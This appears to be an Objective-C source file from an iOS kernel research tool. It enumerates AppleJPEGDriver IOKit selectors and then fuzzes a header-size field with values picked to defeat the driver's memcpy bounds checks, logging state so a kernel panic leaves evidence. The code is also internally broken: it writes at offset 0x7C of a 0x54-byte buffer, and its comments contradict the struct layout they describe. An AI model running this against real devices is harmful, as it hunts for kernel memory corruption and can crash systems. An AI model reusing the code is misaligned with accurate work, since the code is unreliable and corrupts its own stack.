// ProbeJPEG.m
//
// AppleJPEGDriver external-method surface.
//
// The driver has six decode/encode entry points (startDecoder / startEncoder,
// the Ext variants, and the 2024 variants), three generations of IO struct,
// and Apple keeps the legacy ones alive for compatibility. Before touching any
// of them you need the selector numbers, and those only exist in the private
// dispatch table.
//
// This probe calls every selector 0..63 with a zeroed 64-byte input and a
// 256-byte output. Zeroed arguments mean no pointer is ever taken from user
// memory, so the worst case is a rejected call, not a wild dereference.
//
// Return codes:
//   0x0            selector exists and accepted the all-zero struct
//   0xE00002C2     exists, rejected the arguments (bad argument)  <- useful
//   0xE00002C6     bad message id — no such selector
//   0xE00002D8     unsupported
//   0xE00002E2     not permitted for this client type
//
// Output: Documents/jpeg_sel.jsonl, one line per selector.

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#import <string.h>
#import "ProbeLog.h"
#import "Probes.h"

#define JPEG_IN_MAX  64
#define JPEG_OUT_MAX 256

static io_connect_t jpeg_open(void) {
    io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) return 0;

    io_connect_t conn = 0;
    for (uint32_t t = 0; t <= 2; t++) {
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), t, &conn);
        if (kr == KERN_SUCCESS && conn) {
            IOObjectRelease(svc);
            [[ProbeLog shared] log:@"jpeg: opened type=%u conn=0x%x", t, conn];
            return conn;
        }
    }
    IOObjectRelease(svc);
    return 0;
}

static void jpeg_write(NSDictionary *o) {
    @autoreleasepool {
        NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                            NSUserDomainMask, YES);
        if (!docs.count) return;
        NSString *path = [docs[0] stringByAppendingPathComponent:@"jpeg_sel.jsonl"];
        NSMutableString *line = [NSMutableString stringWithString:@"{"];
        [line appendFormat:@"\"selector\":%@,", o[@"selector"]];
        [line appendFormat:@"\"kr\":\"%@\",", o[@"kr"]];
        [line appendFormat:@"\"kr_dec\":%@", o[@"kr_dec"]];
        [line appendString:@"}\n"];
        NSFileHandle *fh = [NSFileHandle fileHandleForWritingAtPath:path];
        NSData *d = [line dataUsingEncoding:NSUTF8StringEncoding];
        if (fh) {
            [fh seekToEndOfFile];
            [fh writeData:d];
            [fh closeFile];
        } else {
            [d writeToFile:path atomically:YES];
        }
    }
}

static const char *jpeg_kr_name(kern_return_t kr) {
    switch (kr) {
        case kIOReturnSuccess:          return "ok";
        case kIOReturnBadArgument:      return "bad-argument";
        case (kern_return_t)0xE00002C6: return "bad-message-id";
        case kIOReturnUnsupported:      return "unsupported";
        case kIOReturnNotPermitted:     return "not-permitted";
        case kIOReturnNoMemory:         return "no-memory";
        default:                        return "other";
    }
}

void ProbeJPEG_Selectors(void) {
    io_connect_t conn = jpeg_open();
    if (!conn) {
        [[ProbeLog shared] log:@"jpeg sel: not openable"];
        return;
    }

    uint8_t in[JPEG_IN_MAX];
    uint8_t out[JPEG_OUT_MAX];
    memset(in, 0, sizeof in);

    int exists = 0, rejected = 0, missing = 0, other = 0;

    for (uint32_t sel = 0; sel < 64; sel++) {
        memset(out, 0, sizeof out);
        size_t outSize = sizeof out;
        kern_return_t kr = IOConnectCallStructMethod(conn, sel, in, sizeof in, out, &outSize);

        if (kr == kIOReturnSuccess) exists++;
        else if (kr == kIOReturnBadArgument) { exists++; rejected++; }
        else if (kr == (kern_return_t)0xE00002C6) missing++;
        else other++;

        [[ProbeLog shared] log:@"jpeg sel %2u -> 0x%08x (%s) out=%zu",
            sel, kr, jpeg_kr_name(kr), outSize];

        jpeg_write(@{ @"selector": @(sel),
                      @"kr": [NSString stringWithFormat:@"0x%08x", kr],
                      @"kr_dec": @(kr) });
    }

    [[ProbeLog shared] log:@"jpeg sel: exists=%d rejected=%d missing=%d other=%d",
        exists, rejected, missing, other];
    IOServiceClose(conn);
}

// ---------------------------------------------------------------------------
// ProbeJPEG_Sweep — find which selector accepts an AppleJPEGDriverIOStruct and
// then walk the one field that is stored twice without validation.
//
// startDecoder (0xfffffff008c4ede0) copies the user struct field-by-field into a
// kalloc_type object and performs no range check on any field. The struct spans
// at least 0x54 bytes:
//   0x00/0x04/0x08/0x0C  u32   geometry
//   0x14 u32 + 0x18 u16        size, duplicated into the request
//   0x20 u8                    three flag bits
//   0x24 u64                   address or length
//   0x2C u32                   subsampling enum, 1..4
//   0x30 16 bytes              pointer + 8 bytes, stored at req+0x10
//   0x40 u64                   address or length
//   0x48 u32                   count, stored at req+0x538
//   0x4C 8 bytes               size
//
// Phase A: all-zero struct, every selector 0..63, note who is not "bad message".
// Phase B: plausible struct for those selectors, note who accepts it.
// Phase C: on the accepting selector, sweep 0x48 over powers of two.
// Every call is preceded by a state file write, so a panic leaves the last
// selector/field value behind.
// ---------------------------------------------------------------------------

static void jpeg_mark(const char *phase, uint32_t sel, uint32_t field) {
    @autoreleasepool {
        NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                            NSUserDomainMask, YES);
        if (!docs.count) return;
        NSString *p = [docs[0] stringByAppendingPathComponent:@"jpeg_state.txt"];
        NSString *s = [NSString stringWithFormat:@"%s sel=%u field=0x%x\n", phase, sel, field];
        [s writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil];
    }
}

void ProbeJPEG_Sweep(void) {
    io_connect_t conn = jpeg_open();
    if (!conn) {
        [[ProbeLog shared] log:@"jpeg sweep: not openable"];
        return;
    }

    uint8_t in[0x54];
    uint8_t out[256];

    // Phase A: all zero, which selectors exist at all
    uint32_t candidates[64];
    int ncand = 0;
    for (uint32_t sel = 0; sel < 64; sel++) {
        memset(in, 0, sizeof in);
        size_t os = sizeof out;
        jpeg_mark("A", sel, 0);
        kern_return_t kr = IOConnectCallStructMethod(conn, sel, in, sizeof in, out, &os);
        if (kr != (kern_return_t)0xE00002C6 && kr != kIOReturnUnsupported) {
            if (ncand < 64) candidates[ncand++] = sel;
            [[ProbeLog shared] log:@"jpeg A: sel %u exists kr=0x%08x", sel, kr];
        }
    }
    [[ProbeLog shared] log:@"jpeg A: %d candidate selectors", ncand];

    // Phase B: plausible geometry, who accepts a well-formed struct
    int accepted[64];
    uint32_t acc_sel[64];
    int nacc = 0;
    for (int i = 0; i < ncand; i++) {
        uint32_t sel = candidates[i];
        memset(in, 0, sizeof in);
        *(uint32_t *)(in + 0x00) = 64;    // width
        *(uint32_t *)(in + 0x04) = 64;    // height
        *(uint32_t *)(in + 0x08) = 64;
        *(uint32_t *)(in + 0x0C) = 64;
        *(uint32_t *)(in + 0x14) = 0x1000;
        *(uint16_t *)(in + 0x18) = 0x1000;
        in[0x20] = 0;
        *(uint32_t *)(in + 0x2C) = 3;     // 4:2:0
        *(uint32_t *)(in + 0x48) = 1;
        size_t os = sizeof out;
        jpeg_mark("B", sel, 0);
        kern_return_t kr = IOConnectCallStructMethod(conn, sel, in, sizeof in, out, &os);
        [[ProbeLog shared] log:@"jpeg B: sel %u plausible kr=0x%08x out=%zu", sel, kr, os];
        if (kr == kIOReturnSuccess) { accepted[nacc] = 1; acc_sel[nacc] = sel; nacc++; }
    }
    [[ProbeLog shared] log:@"jpeg B: %d selectors accepted a plausible struct", nacc];

    // Phase C: sweep the header-size field.
    // Static analysis moved the target: in+0x48 is only a trace tag, while
    // in+0x7c is newHeaderSize fed to a memcpy of up to MARKERRAM_MEM_SIZE
    // (0x1000) and required to be a multiple of 12. 0, 11 and 0x1001 are the
    // values that sit on the wrong side of those two checks.
    if (nacc > 0) {
        uint32_t sel = acc_sel[0];
        const uint32_t vals[] = { 0, 1, 11, 12, 0xFFF, 0x1000, 0x1001, 0x1FF8, 0xFFFFFFFFu };
        for (size_t i = 0; i < sizeof(vals) / sizeof(vals[0]); i++) {
            memset(in, 0, sizeof in);
            *(uint32_t *)(in + 0x00) = 64;
            *(uint32_t *)(in + 0x04) = 64;
            *(uint32_t *)(in + 0x08) = 64;
            *(uint32_t *)(in + 0x0C) = 64;
            *(uint32_t *)(in + 0x14) = 0x1000;
            *(uint16_t *)(in + 0x18) = 0x1000;
            *(uint32_t *)(in + 0x2C) = 3;
            *(uint32_t *)(in + 0x7C) = vals[i];
            size_t os = sizeof out;
            jpeg_mark("C", sel, vals[i]);
            kern_return_t kr = IOConnectCallStructMethod(conn, sel, in, sizeof in, out, &os);
            [[ProbeLog shared] log:@"jpeg C: sel %u newHeaderSize=%u kr=0x%08x out=%zu",
                sel, vals[i], kr, os];
        }
    }

    IOServiceClose(conn);
}
